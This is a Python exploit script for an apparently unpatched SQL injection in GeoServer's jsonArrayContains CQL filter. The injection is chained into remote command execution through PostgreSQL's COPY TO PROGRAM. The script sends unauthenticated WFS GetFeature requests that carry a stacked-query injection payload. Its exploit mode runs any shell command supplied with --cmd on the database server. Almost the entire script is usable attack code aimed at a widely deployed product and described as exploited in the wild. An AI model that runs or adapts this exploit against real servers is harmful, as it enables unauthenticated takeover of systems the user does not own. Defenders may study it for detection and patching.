#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GeoServer jsonArrayContains SQLi -> PostgreSQL COPY TO PROGRAM RCE (0day, no CVE)
Disclosed: 2026-08-12 by @q1uf3ng; in-the-wild exploitation observed by watchTowr/THN
Affects: GeoServer 3.0.0 (GeoTools 35.0, introduced by GEOT-7589) + PostgreSQL 12+ / PostGIS
Requirements:
  - a published layer backed by a PostgreSQL/PostGIS datastore with JSON/JSONB columns
  - the datastore role has pg_execute_server_program (or superuser)
  - WFS 2.0 requests are reachable (no auth)
Usage:
  python3 exp.py check  http://127.0.0.1:3205/geoserver
  python3 exp.py exploit http://127.0.0.1:3205/geoserver --cmd "id > /tmp/jac_poc.txt" \
      --workspace jac_sqli --layer poi_info --column mp
Note: the HTTP response does not return command output; check the marker file and PostgreSQL log on the database server.
     Commands run as the database service OS user (usually postgres).
"""
import argparse, secrets, sys, urllib.error, urllib.parse, urllib.request

UA = "geoserver-jac-poc/1.0"

def build_url(base, workspace, layer, column, cql):
    params = [("service","WFS"),("version","2.0.0"),("request","GetFeature"),
              ("typeNames", f"{workspace}:{layer}"),("outputFormat","application/json"),
              ("CQL_FILTER", cql)]
    return f"{base.rstrip('/')}/{workspace}/ows?{urllib.parse.urlencode(params)}"

def http_get(url, timeout=10):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4096).decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(4096).decode("utf-8","replace")
    except Exception as e:
        return 0, str(e)

def check(base, workspace="jac_sqli", layer="poi_info", column="mp"):
    cases = [
        ("baseline",        f"jsonArrayContains({column},'/x','y')=true",                     200),
        ("non-json-column", f"jsonArrayContains(name,'/x','y')=true",                         400),
        ("stacked-select",  f"jsonArrayContains({column},'/x','y\")\'\') OR 1=1)) AS gt_injected; SELECT 1 --')=true", 400),
    ]
    ok = True
    for name, cql, want in cases:
        url = build_url(base, workspace, layer, column, cql)
        st, body = http_get(url)
        hit = (st == want)
        ok &= hit
        print(f"[{'OK' if hit else 'FAIL'}] {name}: HTTP {st} (expected {want})")
        if not hit:
            print("     url:", url)
            print("     body:", body[:200])
    return ok

def exploit(base, cmd, workspace="jac_sqli", layer="poi_info", column="mp", marker=None):
    if marker is None:
        marker = f"/tmp/jac_rce_{secrets.token_hex(4)}.txt"
    # inner SQL single quotes must be doubled (outer string concat), then stacked into the jsonArrayContains close
    inner = f"COPY (SELECT 1) TO PROGRAM '{cmd}'"
    sql = inner.replace("'", "''")
    cql = (f"jsonArrayContains({column},'/x','y\")\'\') OR 1=1)) AS gt_injected; "
           f"{sql} --')=true")
    url = build_url(base, workspace, layer, column, cql)
    print("[*] marker file:", marker)
    print("[*] command:", cmd)
    print("[*] sending WFS GetFeature (unauthenticated)...")
    st, body = http_get(url)
    print(f"[i] HTTP {st} (400 is the expected stacking signal)")
    print("[!] verify the marker file and PostgreSQL log on the database server:")
    print(f"    ls -l {marker} && cat {marker}")
    print("    the PostgreSQL log should contain: COPY (SELECT 1) TO PROGRAM ...")
    return st in (400, 200)

def main():
    ap = argparse.ArgumentParser(description="GeoServer jsonArrayContains SQLi->RCE (0day)")
    ap.add_argument("mode", choices=["check","exploit"])
    ap.add_argument("base", help="GeoServer base URL, e.g. http://127.0.0.1:3205/geoserver")
    ap.add_argument("--cmd", default="id > /tmp/jac_poc.txt")
    ap.add_argument("--workspace", default="jac_sqli")
    ap.add_argument("--layer", default="poi_info")
    ap.add_argument("--column", default="mp")
    ap.add_argument("--marker", default=None)
    a = ap.parse_args()
    if a.mode == "check":
        ok = check(a.base, a.workspace, a.layer, a.column)
    else:
        ok = exploit(a.base, a.cmd, a.workspace, a.layer, a.column, a.marker)
    sys.exit(0 if ok else 1)

if __name__ == "__main__":
    main()
